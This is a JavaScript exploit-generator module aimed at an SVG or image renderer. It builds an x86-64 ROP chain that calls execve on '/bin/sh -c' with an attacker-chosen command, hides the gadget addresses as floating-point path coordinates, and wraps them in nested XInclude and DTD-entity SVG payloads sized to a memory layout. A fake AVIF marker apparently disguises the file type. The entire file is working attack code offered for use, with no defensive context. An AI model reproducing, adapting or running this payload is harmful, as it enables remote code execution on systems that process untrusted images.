import { readFileSync } from 'node:fs';
const NS = 'http://www.w3.org/2001/XInclude'
const MARK = '<!--ftypavif-->'
export const MAX_COMMAND_BYTES = 71
export const TARGET_PATH_LENGTH = 1270
export const SLOTS = ['POP_RDI', 'POP_RAX', 'POP_RSI', 'POP_RDX', 'STOSQ_RET', 'EXECVE_PLT', 'SCRATCH', 'PIVOT_LOAD', 'PIVOT_STACK']
const asAddr = (v) => typeof v === 'string' ? parseInt(v.replace(/^0x/i, ''), 16) : v
export function readTable(path) {
  const doc = JSON.parse(readFileSync(path, 'utf8'))
  const src = doc.resolved && Object.keys(doc.resolved).length ? doc.resolved : doc
  const t = {}
  for (const s of SLOTS) t[s] = asAddr(src[s])
  t.SLACK = 'SLACK' in src ? asAddr(src.SLACK) : 6
  return { label: doc.label || path, G: t }
}
const bytesToDouble = (s) => {
  const b = Buffer.alloc(8)
  const t = Buffer.from(s, 'ascii')
  t.copy(b, 0, 0, Math.min(8, t.length))
  return b.readDoubleLE(0)
}
export const addrToDouble = (n) => {
  const b = Buffer.alloc(8)
  b.writeUInt32LE(n >>> 0, 0)
  return b.readDoubleLE(0)
}
const coord = (d) => {
  if (!Number.isFinite(d)) throw new Error('non-finite coordinate')
  if (d === 0) return '0'
  let t = String(d)
  if (t.includes('e')) {
    const [m, e] = t.split('e')
    t = m + 'e' + (Number(e) >= 0 ? '+' : '') + Number(e)
  }
  return t
}
export function buildRop(command, G) {
  if (command.length > MAX_COMMAND_BYTES) throw new Error('command too long')
  if (/[^\x20-\x7e]/.test(command)) throw new Error('command must be printable ASCII')
  const terminated = command + '\u0000'
  const cmdQwords = []
  for (let o = 0; o < terminated.length; o += 8) cmdQwords.push(bytesToDouble(terminated.slice(o, o + 8)))
  const argv = G.SCRATCH + 16 + cmdQwords.length * 8
  const writes = [
    bytesToDouble('/bin/sh'), bytesToDouble('-c'), ...cmdQwords,
    addrToDouble(G.SCRATCH), addrToDouble(G.SCRATCH + 8), addrToDouble(G.SCRATCH + 16), 0,
  ]
  const filler = G.SLED ? addrToDouble(G.PIVOT_LOAD) : 0
  const chain = new Array(G.SLACK).fill(filler).concat(
    addrToDouble(G.POP_RDI), addrToDouble(G.SCRATCH))
  for (const v of writes) chain.push(addrToDouble(G.POP_RAX), v, addrToDouble(G.STOSQ_RET))
  chain.push(
    addrToDouble(G.POP_RDI), addrToDouble(G.SCRATCH),
    addrToDouble(G.POP_RSI), addrToDouble(argv),
    addrToDouble(G.POP_RDX), 0, addrToDouble(G.EXECVE_PLT),
  )
  if (chain.length > 60) throw new Error('ROP chain does not fit')
  return chain
}
export function buildPath(rop, G) {
  const cmds = {
    M: 'M0 0', C: 'C0 0 0 0 0 0', A: 'A1 1 0 0 0 0 0', P: 'A1 1 0 0 1 0 0',
    R: `A0 ${coord(addrToDouble(G.PIVOT_STACK))} ${coord(addrToDouble(G.PIVOT_LOAD))} 0 0 0 0`,
    H: 'H0', Z: 'Z',
  }
  const kinds = new Array(152).fill('M')
  for (let i = 24; i < 30; i++) kinds[i] = 'Z'
  kinds[30] = 'A'
  for (let i = 41; i < 54; i++) kinds[i] = 'Z'
  kinds[54] = 'H'; kinds[60] = 'A'; kinds[61] = 'H'; kinds[62] = 'H'; kinds[63] = 'H'
  kinds[132] = 'P'; kinds[136] = 'Z'; kinds[137] = 'R'
  for (let i = 144; i < 152; i++) kinds[i] = 'C'
  const pathCommands = kinds.map((k) => cmds[k])
  const coords = rop.map(coord)
  coords.push(...new Array(Math.max(0, 60 - coords.length)).fill('0'))
  for (let i = 138; i < 144; i++) {
    const off = (i - 138) * 2
    pathCommands[i] = `M${coords[off]} ${coords[off + 1]}`
  }
  for (let i = 144; i < 152; i++) {
    const off = 12 + (i - 144) * 6
    pathCommands[i] = 'C' + coords.slice(off, off + 6).join(' ')
  }
  return `<path stroke="black" d="${pathCommands.join(' ')}"/>`
}
export function rcePayload(command, padBaseline, G) {
  const path = buildPath(buildRop(command, G), G)
  const pad = padBaseline + TARGET_PATH_LENGTH - path.length
  if (pad < 0) throw new Error('path exceeds proved entity layout')
  const included =
    '<?xml version="1.0"?>\n' +
    '<!DOCTYPE svg [<!ENTITY active "R">]>\n' +
    '<svg xmlns="http://www.w3.org/2000/svg" width="64" height="64"/>'
  const include = `<xi:include xmlns:xi="${NS}" href="data:image/svg+xml;base64,${Buffer.from(included).toString('base64')}" parse="xml"/>`
  const expansion = ' '.repeat(pad) + include + path
  const nested =
    '<?xml version="1.0"?>\n' +
    `<!DOCTYPE svg [<!ENTITY active '${expansion}'>]>\n` +
    '<svg xmlns="http://www.w3.org/2000/svg" xmlns:xi="' + NS + '" width="64" height="64">' +
    '&active;</svg>'
  const nestedUrl = 'data:image/svg+xml,' + encodeURIComponent(nested).replace(/%20/g, ' ')
  return MARK + '<svg xmlns="http://www.w3.org/2000/svg" xmlns:xi="' + NS + '" width="64" height="64">' +
    `<xi:include xmlns:xi="${NS}" href="${nestedUrl}" parse="xml"/>` + '</svg>'
}
